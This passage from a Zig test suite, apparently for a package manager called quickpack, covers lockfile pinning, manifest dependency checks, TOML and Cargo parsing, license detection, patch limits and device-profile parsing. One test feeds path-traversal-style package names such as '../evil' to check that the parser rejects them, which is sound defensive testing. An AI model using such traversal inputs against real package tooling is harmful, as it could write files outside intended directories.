        \\        sha256: {s}
        \\        edges:
        \\          - from: "root:demo"
        \\            want: "^0.1.0"
        \\            tag: "quickbatch@0.1.2"
        \\      extra:
        \\        kind: libs
        \\        source: github
        \\        resolved: git+https://github.com/quicksilver-ai/quicksilver.git
        \\        base_identity_sha256: "{s}"
        \\        commit: {s}
        \\        install_path: .quickpack/libs/extra
        \\        sha256: {s}
        \\        edges:
        \\          - from: core
        \\            want: "^0.1.0"
        \\            tag: "v0.1.0"
        \\
    , .{ res_hex, core_base, sha, tree, core_base, sha, tree });
    defer alloc.free(trans_valid_yaml);
    var lf_trans = try manifest.Lockfile.decodeForReader(alloc, trans_valid_yaml);
    defer lf_trans.deinit();
    if (lf_trans.sections.items[0].entries.items[1].commit) |old_c| alloc.free(old_c);
    lf_trans.sections.items[0].entries.items[1].commit = try alloc.dupe(u8, "main");
    try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.validatePublishLock(alloc, &m, &lf_trans));

    // Lock missing non-endpoint dep `core` -> refused.
    var lf_empty = try manifest.Lockfile.decodeForReader(alloc, "version: 4\nsections: {}\n");
    defer lf_empty.deinit();
    try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.validatePublishLock(alloc, &m, &lf_empty));

    // Legacy v2 and v3 locks -> refused with LegacyLockfile.
    var lf_v2 = try manifest.Lockfile.decodeForReader(alloc, "version: 2\nresolution: null\npackages: {}\n");
    defer lf_v2.deinit();
    try std.testing.expectError(fetcher.FetchError.LegacyLockfile, fetcher.validatePublishLock(alloc, &m, &lf_v2));
    var lf_v3 = try manifest.Lockfile.decodeForReader(alloc, "version: 3\nresolution: null\npackages: {}\n");
    defer lf_v3.deinit();
    try std.testing.expectError(fetcher.FetchError.LegacyLockfile, fetcher.validatePublishLock(alloc, &m, &lf_v3));
}

fn containsCaseInsensitive(haystack: []const u8, needle: []const u8) bool {
    if (needle.len == 0) return true;
    if (haystack.len < needle.len) return false;
    var i: usize = 0;
    while (i + needle.len <= haystack.len) : (i += 1) {
        if (std.ascii.eqlIgnoreCase(haystack[i .. i + needle.len], needle)) return true;
    }
    return false;
}

fn checkManifestNoQuickmetal(m: *const manifest.Manifest, label: []const u8) !void {
    for (m.deps.items) |dep| {
        if (std.ascii.eqlIgnoreCase(dep.name, "quickmetal")) {
            std.debug.print("PG-0Q (#587): consumer manifest {s} declares quickmetal dependency\n", .{label});
            return error.UnexpectedQuickmetalDep;
        }
        if (dep.repo) |r| {
            if (containsCaseInsensitive(r, "quickmetal")) {
                std.debug.print("PG-0Q (#587): consumer manifest {s} declares repo targeting quickmetal: {s}\n", .{ label, r });
                return error.UnexpectedQuickmetalDep;
            }
        }
        if (dep.subdir) |sub| {
            if (containsCaseInsensitive(sub, "quickmetal")) {
                std.debug.print("PG-0Q (#587): consumer manifest {s} declares subdir targeting quickmetal: {s}\n", .{ label, sub });
                return error.UnexpectedQuickmetalDep;
            }
        }
        if (dep.path) |p| {
            if (containsCaseInsensitive(p, "quickmetal")) {
                std.debug.print("PG-0Q (#587): consumer manifest {s} declares path targeting quickmetal: {s}\n", .{ label, p });
                return error.UnexpectedQuickmetalDep;
            }
        }
        if (dep.url) |u| {
            if (containsCaseInsensitive(u, "quickmetal")) {
                std.debug.print("PG-0Q (#587): consumer manifest {s} declares url targeting quickmetal: {s}\n", .{ label, u });
                return error.UnexpectedQuickmetalDep;
            }
        }
    }
}

fn checkConsumerManifestNoQuickmetal(alloc: std.mem.Allocator, io: std.Io, rel_path: []const u8) !void {
    const txt = try std.Io.Dir.cwd().readFileAlloc(io, rel_path, alloc, .limited(manifest.manifest_max_bytes));
    defer alloc.free(txt);
    var m = try manifest.Manifest.parseFromYaml(alloc, txt);
    defer m.deinit();
    try checkManifestNoQuickmetal(&m, rel_path);
}

fn walkPackagesQuickpackManifests(
    alloc: std.mem.Allocator,
    io: std.Io,
    root_prefix: []const u8,
    rel_dir: []const u8,
    checked: *usize,
) !void {
    const open_path = try std.fmt.allocPrint(alloc, "{s}{s}", .{ root_prefix, rel_dir });
    defer alloc.free(open_path);
    var dir = try store_mod.Dir.openPath(alloc, open_path);
    defer dir.close();
    var it = try dir.iterate();
    defer it.deinit();
    while (try it.next()) |ent| {
        if (ent.kind == .directory) {
            if (std.mem.eql(u8, ent.name, ".git") or
                std.mem.eql(u8, ent.name, ".zig-cache") or
                std.mem.eql(u8, ent.name, "zig-out") or
                std.mem.eql(u8, ent.name, ".quickpack") or
                std.mem.eql(u8, ent.name, "node_modules"))
            {
                continue;
            }
            const sub = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ rel_dir, ent.name });
            defer alloc.free(sub);
            try walkPackagesQuickpackManifests(alloc, io, root_prefix, sub, checked);
        } else if (ent.kind == .file and std.mem.eql(u8, ent.name, "quickpack.yaml")) {
            const rel_full = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ rel_dir, ent.name });
            defer alloc.free(rel_full);
            // `packages/backends/quickmetal/quickpack.yaml` is the quickmetal package's own manifest, not a consumer.
            if (std.mem.eql(u8, rel_full, "packages/backends/quickmetal/quickpack.yaml")) continue;
            const disk_path = try std.fmt.allocPrint(alloc, "{s}{s}", .{ root_prefix, rel_full });
            defer alloc.free(disk_path);
            try checkConsumerManifestNoQuickmetal(alloc, io, disk_path);
            checked.* += 1;
        }
    }
}

test "PG-0Q (#587): no shipped consumer quickpack.yaml declares quickmetal backend dependency" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const root_prefix = repoRootPrefix(io);

    var checked: usize = 0;
    const root_manifest = try std.fmt.allocPrint(alloc, "{s}quickpack.yaml", .{root_prefix});
    defer alloc.free(root_manifest);
    try checkConsumerManifestNoQuickmetal(alloc, io, root_manifest);
    checked += 1;
    try walkPackagesQuickpackManifests(alloc, io, root_prefix, "packages", &checked);
    // Guard against vacuous pass if directory layout changes.
    try std.testing.expect(checked >= 10);

    // Refuses a repo-only reference (`repo: quicksilver-ai/quickmetal-plugin`) even when name/subdir/path/url don't match.
    {
        var m_repo = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: consumer_repo_only
            \\  version: 0.1.0
            \\backends:
            \\  metal_plugin:
            \\    source: github
            \\    repo: quicksilver-ai/quickmetal-plugin
            \\    version: "^0.1.0"
            \\
        );
        defer m_repo.deinit();
        try std.testing.expectError(error.UnexpectedQuickmetalDep, checkManifestNoQuickmetal(&m_repo, "<inline-repo>"));
    }

    // Comment-only mention of quickmetal is not a dependency (field-scoped check).
    {
        var m_comment = try manifest.Manifest.parseFromYaml(alloc,
            \\# Note: quickmetal is optional; Apple Silicon uses the built-in Metal backend by default.
            \\package:
            \\  name: consumer_comment_only
            \\  version: 0.1.0
            \\
        );
        defer m_comment.deinit();
        try checkManifestNoQuickmetal(&m_comment, "<inline-comment>");
    }
}

test "#787 PR 2b: backend:cuda shorthand populates files and entrypoints and root quickpack.yaml has no subdir backends" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    // 1. `backend:cuda@v0.1.0` must populate `files` from `cuda_backend_files` (with build.zig +
    //    packages/backends/quickcuda, without packages/quickpack) and `entrypoints["cuda"]` using
    //    `{ext}` + `qs_backend_plugin_init_v3`, and resolve via `selectExpectedBuiltLibraryRelAlloc`.
    var d_cuda = try manifest.parseShorthandSpec(alloc, "backend:cuda@v0.1.0", null, null);
    defer d_cuda.deinit(alloc);
    try std.testing.expectEqual(manifest.cuda_backend_files.len, d_cuda.files.items.len);
    for (manifest.cuda_backend_files, d_cuda.files.items) |want, got| {
        try std.testing.expectEqualStrings(want, got);
    }
    const ep_cuda = d_cuda.resolveEntrypoint("cuda") orelse return error.TestUnexpectedResult;
    try std.testing.expectEqualStrings("zig-out/lib/libquickcuda{ext}", ep_cuda.library);
    try std.testing.expectEqualStrings("qs_backend_plugin_init_v3", ep_cuda.symbol.?);
    const ep_cuda_linux = try manifest.resolveLibraryPathAlloc(alloc, ep_cuda.library, "linux");
    defer alloc.free(ep_cuda_linux);
    try std.testing.expectEqualStrings("zig-out/lib/libquickcuda.so", ep_cuda_linux);
    if (try fetcher.selectExpectedBuiltLibraryRelAlloc(alloc, &d_cuda, null, "cuda", "linux")) |built_rel| {
        defer alloc.free(built_rel);
        try std.testing.expectEqualStrings("zig-out/lib/libquickcuda.so", built_rel);
    } else return error.TestUnexpectedResult;
    if (try fetcher.selectExpectedBuiltLibraryRelAlloc(alloc, &d_cuda, null, "cuda", "macos")) |built_rel| {
        defer alloc.free(built_rel);
        try std.testing.expectEqualStrings("zig-out/lib/libquickcuda.dylib", built_rel);
    } else return error.TestUnexpectedResult;

    // 2. All 4 backend file subsets from single-owner `packages/quickpack/qpk-paths.tsv` include `build.zig`
    //    and their own `packages/backends/quick<x>`, exclude `packages/quickpack`, and exclude
    //    other backends' plugin directories.
    const backend_catalog = @import("backend_catalog");
    for (backend_catalog.ENTRIES) |entry| {
        const files = manifest.backendFilesForKind(entry.kind);
        try std.testing.expect(files.len > 0);
        const want_dir = try std.fmt.allocPrint(alloc, "packages/backends/{s}", .{entry.lib_name});
        defer alloc.free(want_dir);
        var saw_build_zig = false;
        var saw_own_dir = false;
        for (files) |f| {
            try std.testing.expect(!std.mem.eql(u8, f, "packages/quickpack"));
            if (std.mem.eql(u8, f, "build.zig")) saw_build_zig = true;
            if (std.mem.eql(u8, f, want_dir)) saw_own_dir = true;
            if (std.mem.startsWith(u8, f, "packages/backends/")) {
                try std.testing.expectEqualStrings(want_dir, f);
            }
        }
        try std.testing.expect(saw_build_zig);
        try std.testing.expect(saw_own_dir);
    }

    // 3. `validateQpkPathsSection` accepts `cuda_files`, `hip_files`, `rdna4_files`, rejects
    //    `packages/quickpack` inside each, and rejects unknown section names.
    for ([_][]const u8{ "cuda_files", "hip_files", "rdna4_files" }) |sec| {
        const good_tsv = try std.fmt.allocPrint(alloc, "{s}\tbuild.zig\n{s}\tsrc\n", .{ sec, sec });
        defer alloc.free(good_tsv);
        try std.testing.expectEqual(@as(usize, 2), try manifest.validateQpkPathsSection(good_tsv, sec));

        const bad_qpk = try std.fmt.allocPrint(alloc, "{s}\tpackages/quickpack\n", .{sec});
        defer alloc.free(bad_qpk);
        try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection(bad_qpk, sec));
    }
    try std.testing.expectError(
        error.InvalidQpkPaths,
        manifest.validateQpkPathsSection("vulkan_files\tbuild.zig\n", "vulkan_files"),
    );

    // 4. Root quickpack.yaml must not carry broken `subdir: packages/backends/quick<x>` backend rows.
    const root_prefix = repoRootPrefix(io);
    const root_manifest = try std.fmt.allocPrint(alloc, "{s}quickpack.yaml", .{root_prefix});
    defer alloc.free(root_manifest);
    const raw = try std.Io.Dir.cwd().readFileAlloc(io, root_manifest, alloc, .limited(256 * 1024));
    defer alloc.free(raw);
    var m_root = try manifest.Manifest.parseFromYaml(alloc, raw);
    defer m_root.deinit();
    for (m_root.deps.items) |dep| {
        try std.testing.expect(dep.kind != .backend);
    }
}

test "#496: toml.zig exact depth boundary (32/33) and UTF-8 validation" {
    const alloc = std.testing.allocator;

    // 1. Exact depth boundary around default max_depth = 32:
    //    32 nested arrays must succeed; 33 must fail with MaxDepthExceeded (kills `depth > max_depth + 1` and `>=`).
    {
        var d32: std.ArrayList(u8) = .empty;
        defer d32.deinit(alloc);
        try d32.appendSlice(alloc, "a = ");
        for (0..32) |_| try d32.append(alloc, '[');
        for (0..32) |_| try d32.append(alloc, ']');
        try d32.append(alloc, '\n');
        var doc32 = try toml.parse(alloc, d32.items, .{});
        defer doc32.deinit();
    }
    {
        var d33: std.ArrayList(u8) = .empty;
        defer d33.deinit(alloc);
        try d33.appendSlice(alloc, "a = ");
        for (0..33) |_| try d33.append(alloc, '[');
        for (0..33) |_| try d33.append(alloc, ']');
        try d33.append(alloc, '\n');
        try std.testing.expectError(toml.Error.MaxDepthExceeded, toml.parse(alloc, d33.items, .{}));
    }

    // 2. Invalid UTF-8 in comment and in string must be refused with InvalidToml.
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "# bad \xff comment\na = \"ok\"\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "a = \"bad\xffstr\"\n", .{}));
}

test "#496: adapter.zig Cargo staticlib flag and parseZigZon .name safety and non-struct root" {
    const alloc = std.testing.allocator;

    // 3. Cargo.toml crate-type "staticlib" exact match sets has_staticlib == true.
    {
        var cm = try adapter.parseCargoToml(alloc,
            \\[package]
            \\name = "static_crate"
            \\version = "0.2.0"
            \\
            \\[lib]
            \\crate-type = ["staticlib"]
            \\
        );
        defer cm.deinit(alloc);
        try std.testing.expect(cm.has_staticlib);
        try std.testing.expect(!cm.has_cdylib);
        try std.testing.expect(!cm.has_dylib);
    }
    {
        var cm_rlib = try adapter.parseCargoToml(alloc,
            \\[package]
            \\name = "rlib_crate"
            \\version = "0.2.0"
            \\
            \\[lib]
            \\crate-type = ["rlib"]
            \\
        );
        defer cm_rlib.deinit(alloc);
        try std.testing.expect(!cm_rlib.has_staticlib);
    }

    // 4. parseZigZon rejects unsafe `.name` values (with `/` or `..`), leaving `meta.name == null`.
    for ([_][]const u8{
        ".{ .name = \"../evil\", .version = \"0.1.0\" }\n",
        ".{ .name = \"a/b\", .version = \"0.1.0\" }\n",
    }) |bad_zon| {
        var zm = try adapter.parseZigZon(alloc, bad_zon);
        defer zm.deinit(alloc);
        try std.testing.expect(zm.name == null);
        try std.testing.expectEqualStrings("0.1.0", zm.version.?);
    }

    // 5. parseZigZon refuses non-struct root (top-level array or scalar).
    try std.testing.expectError(error.InvalidAdapter, adapter.parseZigZon(alloc, ".{ 1, 2, 3 }\n"));
    try std.testing.expectError(error.InvalidAdapter, adapter.parseZigZon(alloc, "\"just-a-string\"\n"));
}

test "#496: license.zig Cargo license-file/workspace inheritance, Cargo.toml finding path, and non-string package.json license" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const mit_body =
        \\MIT License
        \\Permission is hereby granted, free of charge, to any person obtaining a copy
        \\of this software and associated documentation files (the "Software"), to deal
        \\in the Software without restriction, including without limitation the rights
        \\to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
        \\copies of the Software, subject to the following conditions:
        \\The above copyright notice and this permission notice shall be included in all
        \\copies or substantial portions of the Software.
        \\
    ;
    const apache_body =
        \\Apache License
        \\Version 2.0, January 2004
        \\http://www.apache.org/licenses/
        \\TERMS AND CONDITIONS FOR USE, REPRODUCTION, AND DISTRIBUTION
        \\
    ;

    // 6a. Cargo.toml `license-file = "CUSTOM_LIC.txt"` (non-LICENSE name so directory scan cannot mask it).
    {
        try tmp.dir.createDirPath(io, "cargo_lf");
        try tmp.dir.writeFile(io, .{
            .sub_path = "cargo_lf/Cargo.toml",
            .data = "[package]\nname = \"lf_demo\"\nversion = \"0.1.0\"\nlicense-file = \"CUSTOM_LIC.txt\"\n",
        });
        try tmp.dir.writeFile(io, .{ .sub_path = "cargo_lf/CUSTOM_LIC.txt", .data = mit_body });
        const dpath = try std.fmt.allocPrint(alloc, "{s}/cargo_lf", .{root});
        defer alloc.free(dpath);
        var dh = try store_mod.Dir.openPath(alloc, dpath);
        defer dh.close();
        var rep = try license.checkPackageLicense(alloc, io, &dh, true, null);
        defer rep.deinit();
        try std.testing.expect(!rep.blocked);
        try std.testing.expectEqualStrings("MIT", rep.primary_license.?);
    }

    // 6b. Cargo.toml `license-file.workspace = true` inheriting `[workspace.package] license-file`.
    {
        try tmp.dir.createDirPath(io, "cargo_ws_lf");
        try tmp.dir.writeFile(io, .{
            .sub_path = "cargo_ws_lf/Cargo.toml",
            .data =
            \\[workspace.package]
            \\license-file = "WS_NOTICE.txt"
            \\
            \\[package]
            \\name = "ws_lf_demo"
            \\version = "0.1.0"
            \\license-file.workspace = true
            \\
            ,
        });
        try tmp.dir.writeFile(io, .{ .sub_path = "cargo_ws_lf/WS_NOTICE.txt", .data = apache_body });
        const dpath = try std.fmt.allocPrint(alloc, "{s}/cargo_ws_lf", .{root});
        defer alloc.free(dpath);
        var dh = try store_mod.Dir.openPath(alloc, dpath);
        defer dh.close();
        var rep = try license.checkPackageLicense(alloc, io, &dh, true, null);
        defer rep.deinit();
        try std.testing.expect(!rep.blocked);
        try std.testing.expectEqualStrings("Apache-2.0", rep.primary_license.?);
    }

    // 6c (minor): Cargo string license finding records the `Cargo.toml` path (not the package dir path).
    {
        try tmp.dir.createDirPath(io, "cargo_str_path");
        try tmp.dir.writeFile(io, .{
            .sub_path = "cargo_str_path/Cargo.toml",
            .data = "[package]\nname = \"p_demo\"\nversion = \"0.1.0\"\nlicense = \"MIT\"\n",
        });
        const dpath = try std.fmt.allocPrint(alloc, "{s}/cargo_str_path", .{root});
        defer alloc.free(dpath);
        var dh = try store_mod.Dir.openPath(alloc, dpath);
        defer dh.close();
        var rep = try license.checkPackageLicense(alloc, io, &dh, true, null);
        defer rep.deinit();
        try std.testing.expect(!rep.blocked);
        try std.testing.expect(rep.findings.items.len >= 1);
        try std.testing.expect(std.mem.endsWith(u8, rep.findings.items[0].path, "/Cargo.toml"));
    }

    // 7. `package.json` with non-string `license` (array or object) fails closed even if an MIT LICENSE file exists.
    for ([_][]const u8{
        "{\"name\":\"arr_pkg\",\"license\":[\"MIT\"]}\n",
        "{\"name\":\"obj_pkg\",\"license\":{\"type\":\"MIT\"}}\n",
    }, 0..) |pkg_json, idx| {
        const sub = try std.fmt.allocPrint(alloc, "npm_non_str_{d}", .{idx});
        defer alloc.free(sub);
        try tmp.dir.createDirPath(io, sub);
        const pj_rel = try std.fmt.allocPrint(alloc, "{s}/package.json", .{sub});
        defer alloc.free(pj_rel);
        const lic_rel = try std.fmt.allocPrint(alloc, "{s}/LICENSE", .{sub});
        defer alloc.free(lic_rel);
        try tmp.dir.writeFile(io, .{ .sub_path = pj_rel, .data = pkg_json });
        try tmp.dir.writeFile(io, .{ .sub_path = lic_rel, .data = mit_body });
        const dpath = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ root, sub });
        defer alloc.free(dpath);
        var dh = try store_mod.Dir.openPath(alloc, dpath);
        defer dh.close();
        var rep = try license.checkPackageLicense(alloc, io, &dh, true, null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(rep.block_reason != null and
            std.mem.indexOf(u8, rep.block_reason.?, "not a string") != null);
    }
}

test "#496: patcher.zig R9 rule id on TooLarge and CR before tab in parseHeaderPath" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 8. `mapDiagErr` sets rule id `R9` when a patch target exceeds `MAX_TARGET_BYTES` (32 MiB).
    {
        try tmp.dir.createDirPath(io, "pkg_big");
        const big_path = try std.fmt.allocPrintSentinel(alloc, "{s}/pkg_big/big.txt", .{root}, 0);
        defer alloc.free(big_path);
        const fd = try std.posix.openatZ(
            std.posix.AT.FDCWD,
            big_path,
            .{ .ACCMODE = .RDWR, .CREAT = true, .TRUNC = true, .CLOEXEC = true },
            0o644,
        );
        defer _ = std.c.close(fd);
        const c_trunc = struct {
            extern "c" fn ftruncate(fildes: std.posix.fd_t, length: std.c.off_t) c_int;
        };
        try std.testing.expectEqual(@as(c_int, 0), c_trunc.ftruncate(fd, 32 * 1024 * 1024 + 1));

        const pkg_big_dir = try std.fmt.allocPrint(alloc, "{s}/pkg_big", .{root});
        defer alloc.free(pkg_big_dir);
        const diff_big =
            \\--- a/big.txt
            \\+++ b/big.txt
            \\@@ -1,1 +1,1 @@
            \\-old
            \\+new
            \\
        ;
        var diag: patcher.Diagnostic = .{};
        try std.testing.expectError(
            patcher.PatchError.TooLarge,
            patcher.applyUnifiedDiffTextDiag(alloc, io, pkg_big_dir, diff_big, &diag),
        );
        try std.testing.expectEqualStrings("R9", diag.ruleId());
    }

    // 9. `parseHeaderPath` strips a `\r` immediately before the `\t<timestamp>` separator.
    {
        try tmp.dir.createDirPath(io, "pkg_crtab");
        try tmp.dir.writeFile(io, .{ .sub_path = "pkg_crtab/f.txt", .data = "old\n" });
        const pkg_cr_dir = try std.fmt.allocPrint(alloc, "{s}/pkg_crtab", .{root});
        defer alloc.free(pkg_cr_dir);
        const diff_cr_tab =
            "--- a/f.txt\r\t2026-01-01 00:00:00\n" ++
            "+++ b/f.txt\r\t2026-01-01 00:00:01\n" ++
            "@@ -1,1 +1,1 @@\n" ++
            "-old\n" ++
            "+new\n";
        var diag: patcher.Diagnostic = .{};
        try patcher.applyUnifiedDiffTextDiag(alloc, io, pkg_cr_dir, diff_cr_tab, &diag);
        const got = try tmp.dir.readFileAlloc(io, "pkg_crtab/f.txt", alloc, .limited(64));
        defer alloc.free(got);
        try std.testing.expectEqualStrings("new\n", got);
    }
}

test "#419: generateNotices summary table shows 16 hex digits after sha256-tree-v2 prefix" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    try tmp.dir.createDirPath(io, "store/libs/demo");
    try tmp.dir.writeFile(io, .{
        .sub_path = "store/libs/demo/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    const store_path = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store_path);

    const full_sha = "sha256-tree-v2:7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b";
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    var demo_edges: std.ArrayListUnmanaged(manifest.LockEdge) = .empty;
    try demo_edges.append(alloc, .{
        .from = try alloc.dupe(u8, "root:app"),
        .want = try alloc.dupe(u8, "^1.0.0"),
        .tag = try alloc.dupe(u8, "v1.0.0"),
    });
    try lf.entries.append(alloc, .{
        .name = try alloc.dupe(u8, "demo"),
        .kind = .lib,
        .source = .path,
        .resolved = try alloc.dupe(u8, "path:../demo"),
        .base_identity_sha256 = try alloc.dupe(u8, manifest.BASE_INPUTS_PREFIX ++ "7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b"),
        .sha256 = try alloc.dupe(u8, full_sha),
        .edges = demo_edges,
    });

    var opened_st = try store_mod.Store.openRoot(alloc, store_path);
    defer opened_st.deinit(alloc);
    const notices = try lf.generateNotices(alloc, io, &opened_st.ok, "app", "0.1.0");
    defer alloc.free(notices);

    try std.testing.expect(std.mem.indexOf(u8, notices, "| `demo` | `1.0.0` | `MIT` | direct | `path:../demo` | `7a8b9c0d1e2f3a4b` |") != null);
    try std.testing.expect(std.mem.indexOf(u8, notices, "- Content SHA-256: `" ++ full_sha ++ "`") != null);
}

test "#412/#413: resolution.checkFingerprint validates section fingerprint and detects drift" {
    const alloc = std.testing.allocator;
    const resolution = @import("resolution.zig");

    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: fp-unit
        \\  version: 0.1.0
        \\
    );
    defer m.deinit();

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const triple_a: manifest.TargetTriple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" };
    const triple_b: manifest.TargetTriple = .{ .backend = "cpu", .os = "linux", .arch = "x86_64" };
    try lf.upsertSection(.{
        .key = try alloc.dupe(u8, "cpu/macos/arm64"),
        .backend = try alloc.dupe(u8, "cpu"),
        .os = try alloc.dupe(u8, "macos"),
        .arch = try alloc.dupe(u8, "arm64"),
    });
    const sec = lf.findSectionMut("cpu/macos/arm64").?;

    const inputs = try resolution.prepare(&m);
    sec.resolution = try sec.fingerprint(alloc, &m, false, inputs);
    const hit = try resolution.checkFingerprint(&lf, &m, triple_a, null, "qpk verify");
    try std.testing.expect(hit.sort_lists);
    try std.testing.expectError(
        error.NoSectionForBackend,
        resolution.checkFingerprint(&lf, &m, triple_b, null, "qpk verify"),
    );
    try std.testing.expectError(
        error.ResolutionDrift,
        resolution.checkFingerprint(&lf, &m, triple_a, true, "qpk"),
    );

    // Env target detection for verify (#412/#695: single reader declaration.classify).
    {
        var d0 = try declaration.classify(alloc, .{}, .{}, "");
        defer d0.deinit(alloc);
        try std.testing.expect(!d0.hasAny());
    }
    {
        var d1 = try declaration.classify(alloc, .{}, .{ .endpoint = "cpu" }, "");
        defer d1.deinit(alloc);
        try std.testing.expect(d1.hasAny());
    }
}

test "#620 (Test 2): parseDeviceProfileYamlAt matches parseCompleteProfile field-by-field" {
    const alloc = std.testing.allocator;
    const dm = @import("quickdevice").devmatch;

    const expectOptEq = struct {
        fn run(want: ?[]const u8, got: ?[]const u8) !void {
            if (want) |w| {
                try std.testing.expect(got != null);
                try std.testing.expectEqualStrings(w, got.?);
            } else {
                try std.testing.expect(got == null);
            }
        }
    }.run;

    const knownOrNull = struct {
        fn run(s: []const u8) ?[]const u8 {
            if (s.len == 0 or std.ascii.eqlIgnoreCase(s, "unknown")) return null;
            return s;
        }
    }.run;

    const nzU32 = struct {
        fn run(v: u32) ?u64 {
            return if (v == 0) null else @as(u64, v);
        }
    }.run;

    const nzU64 = struct {
        fn run(v: u64) ?u64 {
            return if (v == 0) null else v;
        }
    }.run;

    const cases = [_]struct {
        name: []const u8,
        yaml: []const u8,
        want_unified: ?bool,
        want_device_id: ?[]const u8,
    }{
        .{
            .name = "full_flat",
            .yaml =
            \\schema_version: 1
            \\name: "Apple M5 Ultra"
            \\device_id: apple-m5-ultra-80c
            \\chip: "Apple M5 Ultra"
            \\vendor: apple
            \\arch: arm64
            \\os: macos
            \\gpu_family: apple10
            \\endpoints: [metal, cpu]
            \\cpu_cores: 32
            \\gpu_cores: 80
            \\vram_gb: 512
            \\unified_memory: true
            \\memory_bandwidth_gbs: 800
            \\shared_mem_kb: 32
            \\max_threads_per_group: 1024
            \\os_version: "26.2"
            \\driver_version: "26.2"
            \\runtime_abi: "metal4"
            \\features: [metal4, nax_fp16]
            \\tags: [lab, fast]
            \\overrides:
            \\  TILE_M: "64"
            \\
            ,
            .want_unified = true,
            .want_device_id = "apple-m5-ultra-80c",
        },
        .{
            .name = "name_only_derived_id",
            .yaml =
            \\schema_version: 1
            \\name: "Lab Box M4"
            \\vendor: apple
            \\endpoints: [metal]
            \\
            ,
            .want_unified = null,
            .want_device_id = "lab-box-m4",
        },
        .{
            .name = "chip_only_derived_id",
            .yaml =
            \\schema_version: 1
            \\chip: "Apple M4 Max"
            \\vendor: apple
            \\endpoints: [metal]
            \\unified_memory: false
            \\
            ,
            .want_unified = false,
            .want_device_id = "apple-m4-max",
        },
        .{
            .name = "literal_unknown_and_zero_counts",
            .yaml =
            \\schema_version: 1
            \\device_id: unknown
            \\chip: unknown
            \\vendor: unknown
            \\arch: unknown
            \\os: unknown
            \\gpu_family: unknown
            \\driver_version: unknown
            \\runtime_abi: unknown
            \\cpu_cores: 0
            \\gpu_cores: 0
            \\vram_gb: 0
            \\memory_bandwidth_gbs: 0
            \\shared_mem_kb: 0
            \\max_threads_per_group: 0
            \\endpoints: [metal]
            \\overrides: null
            \\
            ,
            .want_unified = null,
            .want_device_id = null,
        },
        .{
            .name = "device_wrapper_and_unknown_scalar",
            .yaml =
            \\device:
            \\  schema_version: 1
            \\  device_id: wrapped-m5
            \\  vendor: apple
            \\  endpoints: [metal]
            \\  slc_exclusive_bytes: 67108864
            \\
            ,
            .want_unified = null,
            .want_device_id = "wrapped-m5",
        },
    };

    for (cases) |tc| {
        var diag: dm.yaml.ProfileDiagnostic = .{};
        var prof = try dm.yaml.parseCompleteProfile(alloc, tc.yaml, &diag);
        defer prof.deinit(alloc);

        var probe: recipe.OwnedHostProbe = .{ .endpoint = try alloc.dupe(u8, "metal") };
        defer probe.deinit(alloc);
        try recipe.parseDeviceProfileYamlAt(alloc, tc.yaml, tc.name, &probe, true);

        // Identity + string fields: qpk maps "unknown"/empty to null, otherwise exact match.
        try expectOptEq(tc.want_device_id, probe.device_id);
        try expectOptEq(knownOrNull(prof.name), probe.name);
        try expectOptEq(knownOrNull(prof.os_version), probe.os_version);
        try expectOptEq(knownOrNull(prof.device_id), probe.device_id);
        try expectOptEq(knownOrNull(prof.device_id), probe.device);
        try expectOptEq(knownOrNull(prof.chip), probe.chip);
        try expectOptEq(if (prof.vendor == .unknown) null else prof.vendor.asString(), probe.vendor);
        try expectOptEq(if (prof.arch == .unknown) null else prof.arch.asString(), probe.arch);
        try expectOptEq(if (prof.os == .unknown) null else prof.os.asString(), probe.os);
        try expectOptEq(knownOrNull(prof.gpu_family), probe.gpu_family);
        try expectOptEq(knownOrNull(prof.driver_version), probe.driver_version);
        try expectOptEq(knownOrNull(prof.runtime_abi), probe.runtime_abi);

        // Counts: qpk maps 0 to null, otherwise exact match.
        try std.testing.expectEqual(nzU32(prof.cpu_cores), probe.cpu_cores);
        try std.testing.expectEqual(nzU32(prof.gpu_cores), probe.gpu_cores);
        try std.testing.expectEqual(nzU64(prof.vram_gb), probe.memory_gib);
        try std.testing.expectEqual(nzU64(prof.memory_bandwidth_gbs), probe.memory_bandwidth_gbs);
        try std.testing.expectEqual(nzU32(prof.shared_mem_kb), probe.shared_mem_kb);
        try std.testing.expectEqual(nzU32(prof.max_threads_per_group), probe.max_threads_per_group);

        // unified_memory provenance: null when omitted, bool when explicitly present.
        try std.testing.expectEqual(tc.want_unified, probe.unified_memory);

        // Lists + overrides exact parity.
